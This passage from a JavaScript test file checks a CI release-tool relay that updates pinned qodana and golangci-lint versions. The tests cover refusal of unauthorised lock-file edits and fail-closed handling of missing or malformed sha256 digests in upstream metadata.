    assert.equal(readFileSync(stateFile, 'utf8'), beforeState);
    assert.equal(existsSync(output), false);
  }
  // A lock may change only with its own pin: lock-only edits and edits to the other
  // tool's lock beside a bump are refused before any lookup.
  const otherLock = formatReleaseLock('qodana', { ...releaseToolFixtureBase.qodana, assetId: 999 });
  for (const pins of [undefined, bumped]) {
    if (pins) change(releaseToolsPath, pins);
    change(releaseLockPaths.qodana, otherLock);
    await assert.rejects(prepareRelay(), /Refusing an edit to \.github\/qodana-cli-lock\.json without a qodana pin change/, String(pins));
    reset([releaseLockPaths.qodana, releaseToolsPath]);
    assert.equal(existsSync(output), false);
  }
  assert.equal(lookups, 0, 'Rejected proposals never reach the upstream release API');
  // An unchanged pin file is a no-op, without any lookup.
  await prepareRelay();
  assert.match(readFileSync(output, 'utf8'), /^changed=false/m);
  assert.equal(lookups, 0);
  // A PR edit to the generated lock itself is refused after the lookup, before any write.
  change(releaseToolsPath, bumped);
  change(releaseLockPaths['golangci-lint'], 'hand-edited lock\n');
  await assert.rejects(prepareRelay(), /Refusing to overwrite/);
  assert.equal(lookups, 1);
  assert.ok(mock.mock.calls.every(({ arguments: [, options] }) => options.method === 'GET'));
});

test('release tool relay fails closed when upstream metadata lacks a valid digest', async (t) => {
  for (const digest of [undefined, 'sha1:abc', `sha256:${'z'.repeat(64)}`, `sha256:${'8'.repeat(63)}`]) {
    const { change, bump, prepare: prepareRelay, output } = releaseToolsFixture(t, {
      onPublicRequest: (url) => golangciRelease(url, { digest }),
    });
    change(releaseToolsPath, bump('golangci-lint', '2.16.0'));
    await assert.rejects(prepareRelay(), /digest/, String(digest));
    assert.equal(existsSync(output), false);
  }
});
